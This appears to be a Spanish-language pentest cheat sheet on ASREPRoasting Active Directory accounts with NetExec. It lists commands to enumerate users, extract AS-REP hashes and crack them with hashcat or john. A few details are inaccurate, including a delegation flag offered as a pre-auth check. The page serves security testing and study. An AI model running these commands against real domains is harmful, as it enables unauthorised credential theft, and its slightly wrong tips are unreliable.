---
tags:
  - windows
  - active-directory
  - kerberos
  - netexec
  - asreproasting
  - credenciales
  - enum
---
## Uso

ASREPRoasting es una técnica de ataque que aprovecha cuentas de usuario que tienen deshabilitada la pre-autenticación de Kerberos (`DONT_REQ_PREAUTH`). Cuando esta flag está activa, cualquier atacante puede solicitar un AS-REP al KDC sin necesidad de conocer la contraseña, obteniendo un ticket cifrado con la clave del usuario que puede crackearse offline.

NetExec permite identificar estas cuentas y obtener los hashes directamente.

Casos de uso principales:

- Enumerar cuentas con pre-auth deshabilitada
- Extraer hashes AS-REP para cracking offline
- Funciona sin credenciales si se tienen nombres de usuario, o con credenciales para enumeración más completa

---

## Cheat Sheet

```bash
# Buscar cuentas ASREPRoastable con credenciales
nxc ldap <IP> -u <user> -p <pass> --asreproast asrep_hashes.txt

# Buscar cuentas ASREPRoastable sin credenciales (requiere lista de usuarios)
nxc ldap <IP> -u users.txt -p '' --asreproast asrep_hashes.txt

# Ver las cuentas vulnerables en pantalla
nxc ldap <IP> -u <user> -p <pass> --asreproast output.txt

# Cracking del hash con hashcat
hashcat -m 18200 asrep_hashes.txt /usr/share/wordlists/rockyou.txt

# Cracking con john
john --wordlist=/usr/share/wordlists/rockyou.txt asrep_hashes.txt

# Ver formato del hash obtenido
# $krb5asrep$23$usuario@DOMINIO:...
```

Formato del hash extraído:

```
$krb5asrep$23$usuario@CORP.LOCAL:A3B4C5...
```

- Modo hashcat: `18200`
- Modo john: se detecta automáticamente con `--format=krb5asrep`

Flujo completo:

```bash
# 1. Obtener usuarios (si no se tienen)
nxc smb <IP> -u '' -p '' --users

# 2. Buscar ASREPRoastable
nxc ldap <IP> -u usuarios.txt -p '' --asreproast hashes.txt

# 3. Crackear
hashcat -m 18200 hashes.txt rockyou.txt --force
```

---

## Troubleshooting

**No se encuentran cuentas vulnerables**

- Puede que ninguna cuenta tenga `DONT_REQ_PREAUTH` activo (entorno bien configurado)
- Con credenciales válidas la búsqueda es más exhaustiva vía LDAP
- Verificar manualmente con: `nxc ldap <IP> -u <u> -p <p> --trusted-for-delegation`

**Error de conexión LDAP**

- Probar con `--kdcHost` para especificar el KDC directamente
- Verificar que el puerto 389 está accesible: `nmap -p 389 <IP>`
- En algunos entornos solo funciona LDAPS (636): añadir `-d <dominio>` y probar con `ldaps`

**Hash extraído no crackea**

- La contraseña es robusta o no está en el diccionario
- Probar con reglas: `hashcat -m 18200 hashes.txt rockyou.txt -r /usr/share/hashcat/rules/best64.rule`
- Probar con `--force` en hashcat si hay error de hardware

**`KDC_ERR_C_PRINCIPAL_UNKNOWN`**

- El usuario no existe en el dominio
- Validar la lista de usuarios con kerbrute antes

**Necesito más usuarios para el ataque sin credenciales**

- Usar kerbrute para validar usuarios desde wordlist: `kerbrute userenum -d <dominio> --dc <IP> /usr/share/seclists/Usernames/xato-net-10-million-usernames.txt`